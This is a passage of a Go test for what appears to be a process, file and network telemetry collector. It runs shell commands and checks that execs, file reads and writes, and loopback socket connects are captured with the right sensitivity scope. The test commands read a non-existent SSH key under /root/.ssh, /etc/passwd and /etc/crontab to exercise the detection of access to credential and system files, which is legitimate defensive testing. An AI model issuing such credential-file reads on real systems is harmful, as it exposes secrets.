		"cat /root/.ssh/limier_nonexistent_key >/dev/null 2>&1 || true",
		"echo ok > " + outsideWritePath,
	}

	// Exercise real TCP IPv4 connects and UDP connected/unconnected sends without touching external networks.
	hasPython := false
	if pythonPath, err := exec.LookPath("python3"); err == nil {
		hasPython = true
		pySnippet := `import socket; ` +
			`s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(0.2); ` +
			`(s.connect_ex(("127.0.0.1", 1)), s.close()); ` +
			`u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); ` +
			`(u.sendto(b"x", ("127.0.0.1", 5353)), u.close()); ` +
			`u2 = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); ` +
			`(u2.connect(("127.0.0.1", 53)), u2.close())`
		commands = append(commands, fmt.Sprintf("%s -c %q", pythonPath, pySnippet))
	}

	// On multi-CPU hosts, also pin an exec to a non-zero CPU to guard against
	// kernels whose syscall-enter tracepoints only run on CPU 0 (e.g. Ubuntu 7.0).
	nonZeroMarker := ""
	if runtime.NumCPU() > 1 {
		if tasksetPath, err := exec.LookPath("taskset"); err == nil {
			targetCPU := strconv.Itoa(runtime.NumCPU() - 1)
			if exec.Command(tasksetPath, "-c", targetCPU, truePath).Run() == nil {
				nonZeroMarker = "smoke-cpu" + targetCPU
				commands = append(commands, tasksetPath+" -c "+targetCPU+" "+echoPath+" "+nonZeroMarker+" >/dev/null")
			}
		}
	}

	command := exec.Command("/bin/sh", "-lc", strings.Join(commands, "; "))
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("run smoke command: %v\n%s", err, output)
	}

	events, err := stepCapture.Finish(context.Background())
	t.Logf("collector diagnostics: %s", session.diagnosticSummary())
	if err != nil {
		t.Fatalf("finish step capture: %v (%s)", err, session.diagnosticSummary())
	}
	if len(events) == 0 {
		t.Fatalf("events = empty, want child telemetry events (%s)", session.diagnosticSummary())
	}

	assertContainsCommand(t, events, truePath)
	assertContainsCommand(t, events, echoPath+" smoke arg")
	assertContainsArgv(t, events, []string{echoPath, "smoke arg"})
	if nonZeroMarker != "" {
		assertContainsCommand(t, events, echoPath+" "+nonZeroMarker)
	}

	assertContainsFileAccess(t, events, "/etc/passwd", FileAccessRead, FileScopeSensitiveSystem)
	assertContainsFileAccess(t, events, "/root/.ssh/limier_nonexistent_key", FileAccessRead, FileScopeSensitiveCredential)
	assertContainsFileAccess(t, events, outsideWritePath, FileAccessWrite, FileScopeOutsideWorkspaceWrite)

	_, btfErr := os.Stat("/sys/kernel/btf/vmlinux")
	hasBTF := btfErr == nil
	if hasBTF && session != nil {
		if !session.probes.hasTaskFSPwd && session.probes.effectiveSecOpenMode() == secOpenNone {
			t.Fatalf("expected BTF host to activate taskpwd or secopen resolver (%s)", session.diagnosticSummary())
		}
		if kernelHasSymbols("security_file_open") && session.probes.effectiveSecOpenMode() == secOpenNone {
			t.Fatalf("expected BTF host with security_file_open symbol to activate secopen resolver (%s)", session.diagnosticSummary())
		}
	}
	if session != nil && (session.probes.hasTaskFSPwd || (session.probes.effectiveSecOpenMode() != secOpenNone && fileExists("/etc/crontab"))) {
		assertContainsFileAccess(t, events, "/etc/crontab", FileAccessRead, FileScopeSensitiveSystem)
	}
	if session != nil && session.probes.effectiveSecOpenMode() != secOpenNone {
		assertContainsFileAccess(t, events, symlinkTargetPath, FileAccessWrite, FileScopeOutsideWorkspaceWrite)
	}

	if hasPython {
		assertContainsNetworkConnect(t, events, "tcp", "127.0.0.1", 1, NetworkScopeLoopback)
		if session == nil || session.probes.hasUDPSend4 {
			assertContainsNetworkConnect(t, events, "udp", "127.0.0.1", 5353, NetworkScopeLoopback)
		}
		if session == nil || session.probes.hasInetDgramConn || session.probes.hasUDPConn4 {
			assertContainsNetworkConnect(t, events, "udp", "127.0.0.1", 53, NetworkScopeDNS)
		}
	}
}

func fileExists(path string) bool {
	_, err := os.Stat(path)
	return err == nil
}

func assertContainsArgv(t *testing.T, events []Event, want []string) {
	t.Helper()

	for _, event := range events {
		if event.Kind != EventKindProcessExec || len(event.Argv) != len(want) {
			continue
		}
		match := true
		for i := range want {
			if event.Argv[i] != want[i] {
				match = false
				break
			}
		}
		if match {
			return
		}
	}

	t.Fatalf("events = %#v, want process.exec with exact argv %q", events, want)
}

func assertContainsCommand(t *testing.T, events []Event, want string) {
	t.Helper()

	for _, event := range events {
		if event.Kind == EventKindProcessExec && strings.Contains(event.Command, want) {
			return
		}
	}

	t.Fatalf("events = %#v, want process.exec command containing %q", events, want)
}

func assertContainsFileAccess(t *testing.T, events []Event, wantPath string, wantAccess string, wantScope string) {
	t.Helper()

	for _, event := range events {
		if event.Kind == EventKindFileAccess && event.Path == wantPath && event.Access == wantAccess && event.Scope == wantScope {
			return
		}
	}

	t.Fatalf("events = %#v, want file.access %s %q (scope %q)", events, wantAccess, wantPath, wantScope)
}

func assertContainsNetworkConnect(t *testing.T, events []Event, wantProto string, wantAddr string, wantPort int, wantScope string) {
	t.Helper()

	for _, event := range events {
		if event.Kind == EventKindNetworkConnect && event.Protocol == wantProto && event.Address == wantAddr && event.Port == wantPort && event.Scope == wantScope {
			return
		}
	}

	t.Fatalf("events = %#v, want network.connect %s %s:%d (scope %q)", events, wantProto, wantAddr, wantPort, wantScope)
}
